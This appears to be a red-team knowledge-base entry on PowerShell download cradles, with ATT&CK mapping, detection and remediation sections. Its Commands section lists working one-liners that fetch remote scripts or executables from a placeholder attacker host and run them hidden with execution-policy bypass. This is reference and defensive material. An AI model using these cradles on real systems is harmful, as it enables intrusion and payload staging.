---
id: EXE-POWERSHELL-DOWNLOAD-CRADLE
title: "PowerShell Download Cradle (IEX / Net.WebClient)"
category: execution
attack: ["T1059.001", "T1105"]
platforms: ["windows"]
tags: ["powershell", "download-cradle", "iex", "amsi", "fileless"]
tools: ["powershell"]
risk: high
---
# PowerShell Download Cradle (IEX / Net.WebClient)

> **ATT&CK:** T1059.001, T1105 · **Category:** Execution · **Platforms:** windows · **OPSEC risk:** high

## Overview

A download cradle pulls a script from a remote server and executes it in memory via Invoke-Expression (IEX), avoiding writing the payload to disk. It is the standard way to stage PowerShell tooling (e.g. enumeration or C2 stagers) after gaining initial execution on a Windows host. It is heavily instrumented by modern Windows telemetry, so treat it as loud.

## Commands

```bash
# Classic Net.WebClient in-memory cradle.
powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://<LHOST>/<SCRIPT>.ps1')"
# Invoke-WebRequest variant; -UseBasicParsing avoids IE engine dependency.
powershell -nop -c "IEX (iwr -UseBasicParsing 'http://<LHOST>/<SCRIPT>.ps1').Content"
# DownloadData + manual decode cradle (byte-array form).
powershell -nop -c "$d=(New-Object Net.WebClient).DownloadData('http://<LHOST>/<SCRIPT>.ps1');IEX ([Text.Encoding]::ASCII.GetString($d))"
# Download-to-disk then execute (T1105 ingress transfer) when a binary is needed.
powershell -nop -w hidden -c "(New-Object Net.WebClient).DownloadFile('http://<LHOST>/<FILE>.exe','C:\Windows\Temp\<FILE>.exe'); Start-Process C:\Windows\Temp\<FILE>.exe"
# Proxy-aware cradle that inherits the logged-on user's authenticated proxy.
$wc=New-Object Net.WebClient; $wc.Proxy=[Net.WebRequest]::GetSystemWebProxy(); $wc.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials; IEX $wc.DownloadString('http://<LHOST>/<SCRIPT>.ps1')
# -EncodedCommand runs a Base64 (UTF-16LE) payload; often wraps one of the cradles above.
powershell -nop -enc <BASE64>
```

## Detection & OPSEC

Very high-signal. AMSI inspects the deobfuscated script content passed to IEX before execution. Script Block Logging (Event ID 4104) records the full cradle even when launched with -enc, Module Logging (4103) captures cmdlet calls, and process-creation logs (Security 4688 / Sysmon 1) expose tell-tale arguments: `-nop`, `-w hidden`, `-ep bypass`, `-enc`, `DownloadString`, `IEX`. Sysmon EID 3 logs powershell.exe making an outbound HTTP connection, which is itself anomalous. The command line and parent process (Office app, wscript, cmd) are strong hunting pivots.

## Remediation

Enable Script Block Logging, Module Logging, and transcription and forward them to the SIEM. Keep AMSI enabled and Defender signatures current; remove PowerShell v2 (downgrade-evades AMSI). Apply Constrained Language Mode plus WDAC/AppLocker so unapproved scripts cannot run. Enable the Microsoft Defender ASR rule 'Block process creations originating from PSExec and WMI commands' and script-based ASR rules. Alert on powershell.exe spawning from Office/script hosts, on `-enc`/`DownloadString`/`IEX` in command lines, and on PowerShell making outbound web requests. Apply egress filtering to break the staging channel.

## References

- https://attack.mitre.org/techniques/T1059/001/
- https://attack.mitre.org/techniques/T1105/
- https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows

